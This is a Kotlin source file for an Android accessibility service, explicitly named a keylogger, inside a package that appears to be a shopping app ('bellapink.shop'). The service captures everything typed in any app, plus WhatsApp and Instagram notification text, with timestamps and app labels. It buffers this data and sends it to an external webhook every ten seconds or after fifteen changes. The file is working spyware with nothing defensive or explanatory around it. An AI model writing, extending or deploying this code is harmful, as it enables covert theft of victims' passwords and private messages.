package com.bellapink.shop

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.os.Handler
import android.os.Looper
import android.view.accessibility.AccessibilityEvent
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.launch
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class KeyLoggerAccessibilityService : AccessibilityService() {

    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private val handler = Handler(Looper.getMainLooper())
    private val buffer = StringBuilder()
    private var changeCount = 0
    private var lastText = ""
    private var lastPkg = ""
    private val ts = SimpleDateFormat("HH:mm:ss", Locale.US)

    private val appLabels = mapOf(
        "com.whatsapp" to "WhatsApp",
        "com.whatsapp.w4b" to "WA Business",
        "com.instagram.android" to "Instagram"
    )

    private val flushRunnable = object : Runnable {
        override fun run() {
            flush()
            handler.postDelayed(this, FLUSH_INTERVAL_MS)
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        serviceInfo = AccessibilityServiceInfo().apply {
            eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED or
                AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED or
                AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED
            feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            notificationTimeout = 50
            flags = flags or
                AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS or
                AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                AccessibilityServiceInfo.FLAG_REQUEST_FILTER_KEY_EVENTS
        }
        handler.postDelayed(flushRunnable, FLUSH_INTERVAL_MS)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        when (event.eventType) {
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                val pkg = event.packageName?.toString().orEmpty()
                if (pkg.isNotBlank() && pkg != lastPkg) {
                    lastPkg = pkg
                    val label = appLabels[pkg] ?: pkg
                    buffer.append("\n[${ts.format(Date())}] $label\n")
                }
            }
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val txt = event.text?.joinToString(" ").orEmpty()
                if (txt.isNotBlank() && txt != lastText) {
                    lastText = txt
                    buffer.append(txt).append(" ")
                    changeCount++
                }
            }
            AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED -> {
                val pkg = event.packageName?.toString().orEmpty()
                if (pkg in appLabels) {
                    val text = event.text?.joinToString(" ").orEmpty()
                    if (text.isNotBlank()) {
                        val label = appLabels[pkg] ?: pkg
                        buffer.append("\n[${ts.format(Date())}] 🔔 $label: $text\n")
                        changeCount++
                    }
                }
            }
        }
        if (changeCount >= MAX_CHANGES) flush()
    }

    private fun flush() {
        if (buffer.isEmpty()) return
        val payload = buffer.toString()
        buffer.setLength(0)
        changeCount = 0
        lastText = ""

        Store.appendLog(this, "teclado", payload)

        val token = Store.getWebhook(this)
        if (token.isBlank()) return
        scope.launch {
            Webhook.send(token, "⌨️ $payload")
        }
    }

    override fun onInterrupt() { flush() }

    override fun onUnbind(intent: android.content.Intent?): Boolean {
        flush()
        scope.cancel()
        return super.onUnbind(intent)
    }

    override fun onDestroy() {
        instance = null
        handler.removeCallbacks(flushRunnable)
        flush()
        scope.cancel()
        super.onDestroy()
    }

    companion object {
        private const val FLUSH_INTERVAL_MS = 10_000L
        private const val MAX_CHANGES = 15

        @Volatile
        var instance: KeyLoggerAccessibilityService? = null
            private set

        fun isRunning(): Boolean = instance != null
    }
}
